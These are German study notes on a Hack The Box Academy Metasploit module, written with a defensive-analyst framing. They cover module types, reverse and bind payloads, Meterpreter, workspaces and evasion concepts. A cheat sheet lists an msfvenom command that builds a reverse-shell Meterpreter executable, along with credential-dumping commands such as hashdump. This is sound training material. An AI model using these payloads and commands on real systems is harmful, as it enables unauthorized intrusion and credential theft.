# 15 – Using the Metasploit Framework

| Feld | Wert |
|---|---|
| Zertifikat / Position | CJCA, Modul 15 von 20 |
| Schwierigkeit / Typ | Easy / Offensiv |
| Abschnitte | 15 |
| Cubes-Belohnung | +10 |
| Link | [Academy-Seite](https://academy.hackthebox.com/course/preview/using-the-metasploit-framework) |
| Status | ⬜ offen |
| Zuletzt bearbeitet | 2026-12-05 (Notizen vorbereitet) |

Kurzbeschreibung und Prüfungsbezug: [MODULES.md](../../MODULES.md) · Fortschritt: [STATUS.md](../../STATUS.md)

## Lern-Checkliste

- [ ] 01 Preface
- [ ] 02 Introduction to Metasploit
- [ ] 03 Introduction to MSFconsole
- [ ] 04 Modules
- [ ] 05 Targets
- [ ] 06 Payloads
- [ ] 07 Encoders
- [ ] 08 Databases
- [ ] 09 Plugins & Mixins
- [ ] 10 Sessions & Jobs
- [ ] 11 Meterpreter
- [ ] 12 Writing & Importing Modules
- [ ] 13 Introduction to MSFVenom
- [ ] 14 Firewall and IDS/IPS evasion
- [ ] 15 Metasploit-Framework Updates - August 2020

## Kernaussagen (eigene Worte)

> Vorbereitet am 2026-12-05 anhand der Abschnitte (Gliederung, Listen, gezeigte Befehle) und in eigenen Worten erklärt. Lab-Adressen durch Platzhalter ersetzt; keine Antworten auf Modulfragen. Den Teil zu Umgehungstechniken nur als Konzept festgehalten.

**Haltung (Vorwort des Moduls)**
- Metasploit ist ein Werkzeug, kein Ersatz für Verständnis. Gefahren bei blindem Einsatz: Komfortzone, unkontrollierte Risiken beim Kunden, Tunnelblick. Erst verstehen, was ein Modul tut, dann einsetzen.

**Aufbau**
- Metasploit Framework (frei, Konsole `msfconsole`) vs. Metasploit Pro (kommerziell: GUI, Assistenten, Task Chains, Phishing, Berichte, Nexpose-Anbindung).
- Verzeichnisse unter `/usr/share/metasploit-framework/`: `modules/`, `plugins/`, `scripts/`, `tools/`, dazu `data/`, `documentation/`, `lib/`. Eigene Erweiterungen unter `~/.msf4/`.
- Ablauf eines Einsatzes nach MSF-Logik: Enumeration → Vorbereitung → Exploitation → Rechteausweitung → Post-Exploitation.

**Module**
- Typen: Auxiliary (Scanner, Fuzzer, Hilfsfunktionen), Exploits, Payloads, Encoders, NOPs, Post (nach dem Zugriff), dazu Plugins.
- Modulname = `<typ>/<os>/<dienst>/<name>`. Suche mit Filtern: `search type:exploit platform:windows cve:2021 rank:excellent <stichwort>`.
- Arbeitsweise: `use <nr|pfad>` → `info` / `options` → `set` (nur dieses Modul) bzw. `setg` (global) für `RHOSTS`, `RPORT`, `LHOST`, `LPORT` → `run`/`exploit`.
- **Targets**: manche Exploits brauchen das genaue Ziel (OS-Version, Sprache, Service Pack), weil Speicheradressen abweichen; `show targets`, `set target <n>`; ohne Angabe versucht das Modul oft eine automatische Erkennung.

**Payloads**
- *Single* (alles in einem, z. B. einfache Reverse-Shell), *Stager* (kleiner Brückenkopf, baut Verbindung auf) + *Stage* (wird nachgeladen, z. B. Meterpreter). Schreibweise: `shell/reverse_tcp` = gestaged, `shell_reverse_tcp` = single.
- Reverse (Ziel verbindet sich zu uns, `LHOST`) vs. Bind (wir verbinden uns zum Ziel). Im Lab `LHOST` auf das VPN-Interface `tun0` setzen.
- **Meterpreter**: läuft im Speicher, kommuniziert verschlüsselt, ist per Erweiterungen ausbaubar. Wichtige Befehle: `help`, `getuid`, `sysinfo`, `ps`, `migrate <PID>` (in stabileren Prozess wechseln), `shell`, `upload`/`download`, `hashdump`, `lsa_dump_secrets` (über kiwi), `background`.

![Reverse vs. Bind und Single vs. Staged – die beiden Grundunterscheidungen bei Payloads.](img/payloads.svg)
*Abb.: Reverse vs. Bind und Single vs. Staged – die beiden Grundunterscheidungen bei Payloads.*

**Encoders, msfvenom, Evasion (Konzept)**
- `msfvenom` erzeugt Payloads als Datei (Formate z. B. exe, elf, aspx, raw) – Nachfolger von `msfpayload` + `msfencode`.
- Encoder (z. B. Shikata Ga Nai) waren früher gegen signaturbasierte Virenscanner gedacht und entfernen „schlechte Zeichen“ (`-b '\x00'`); gegen moderne Endpoint-Erkennung helfen sie kaum. Das Modul zeigt das anhand von VirusTotal-Ergebnissen.
- Schutzebenen, gegen die Evasion arbeitet: Endpoint-Schutz (AV/EDR), Perimeter (Firewall, IDS/IPS), Richtlinien. Erkennungsarten: Signaturen, Heuristik/Anomalie, zustandsbezogene Protokollanalyse, Live-Monitoring im SOC. Für die Verteidigerseite (CJCA!) ist genau diese Liste wichtig.

**Datenbank, Workspaces, Plugins, Sessions**
- PostgreSQL als Backend: `msfdb init|status|run|reinit`, in der Konsole `db_status`. Daten pro Projekt in **Workspaces** trennen (`workspace -a <name>`).
- Scans importieren (`db_import <nmap.xml>`) oder direkt `db_nmap` nutzen; Ergebnisse mit `hosts`, `services`, `creds`, `loot` abfragen; `db_export` zur Sicherung.
- Plugins erweitern die Konsole (z. B. Nessus-Anbindung, Pentest-Plugin), Installation durch Kopieren ins `plugins/`-Verzeichnis und `load <name>`.
- **Sessions & Jobs**: `sessions` (Liste), `sessions -i <n>` (wechseln), `background`/`Ctrl+Z`; `exploit -j` startet als Hintergrundjob (z. B. `multi/handler` als Listener), `jobs -l` zeigt laufende Jobs.

**Eigene Module, Post-Exploitation**
- Fehlende Exploits finden (z. B. mit `searchsploit`), Ruby-Module ins passende Verzeichnis kopieren und mit `reload_all` oder `msfconsole -m` laden. Module nutzen Mixins (z. B. HTTP-Client, Datei-Ablage, Berichtsfunktionen).
- Typischer Ablauf mit msfvenom: Payload erzeugen → auf das Ziel bringen → `multi/handler` mit gleichem Payload/LHOST/LPORT starten → ausführen lassen → Session.
- Rechteausweitung mit `post/multi/recon/local_exploit_suggester` (schlägt lokale Exploits für eine bestehende Session vor).

## Begriffe

| Begriff | Bedeutung (eigene Worte) |
|---|---|
| Exploit / Payload | Ausnutzung der Lücke / Code, der danach läuft |
| Auxiliary | Hilfsmodul ohne Payload (Scanner, Brute Force, Fuzzer) |
| Post-Modul | Modul für die Zeit nach dem Zugriff |
| Stager / Stage | Kleiner Lader / nachgeladener Hauptteil |
| Reverse / Bind Shell | Ziel ruft uns an / wir verbinden uns zum Ziel |
| Meterpreter | Speicherresidenter, erweiterbarer Payload von Metasploit |
| `set` / `setg` | Option für das Modul / global setzen |
| Workspace | Getrennter Datenbereich pro Projekt |
| `multi/handler` | Universeller Listener für eingehende Payload-Verbindungen |
| Encoder | Kodiert Payloads (Bad Chars entfernen; Evasion heute kaum wirksam) |
| Mixin | Wiederverwendbarer Baustein für eigene Module |

## Befehle und Tools (Merkzettel)

```bash
sudo apt update && sudo apt install metasploit-framework
sudo msfdb init && msfconsole -q
msfvenom -l payloads | grep <stichwort>
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ip> LPORT=<port> -f exe -o <datei>
searchsploit <produkt>
```

```text
msf6 > help | help search
msf6 > search type:exploit platform:linux <stichwort>
msf6 > use <nr|pfad>
msf6 > info | options | show targets | show payloads | show encoders
msf6 > set RHOSTS <ziel> | setg LHOST tun0 | set payload <name> | set target <n>
msf6 > run | exploit -j
msf6 > sessions | sessions -i <n> | jobs -l
msf6 > db_status | workspace -a <name> | db_nmap -sV <ziel> | hosts | services | creds | loot
msf6 > load <plugin> | reload_all
meterpreter > getuid | sysinfo | ps | migrate <PID> | shell | hashdump | background
```

## Eigene Beispiele und Übungsnotizen (ohne Lösungen)

- Eigene Checkliste vor jedem `run`: Modul verstanden? Target passend? `RHOSTS`/`LHOST`/`LPORT` korrekt (VPN-IP!)? Payload-Architektur (x86/x64) passend? Workspace richtig?
- Übung für die Verteidigerseite: Einen Meterpreter-Test im eigenen Lab mit Wireshark und Windows-Ereignisprotokollen beobachten und notieren, welche Spuren entstehen.

## Bezug zu Studium und Projekten

- Für die CJCA-Rolle (Analyst) ist Metasploit vor allem nützlich, um Angriffe zu verstehen, die man später in Logs und SIEM wiedererkennen soll (Module 16–20).

## Offene Fragen

_noch offen_
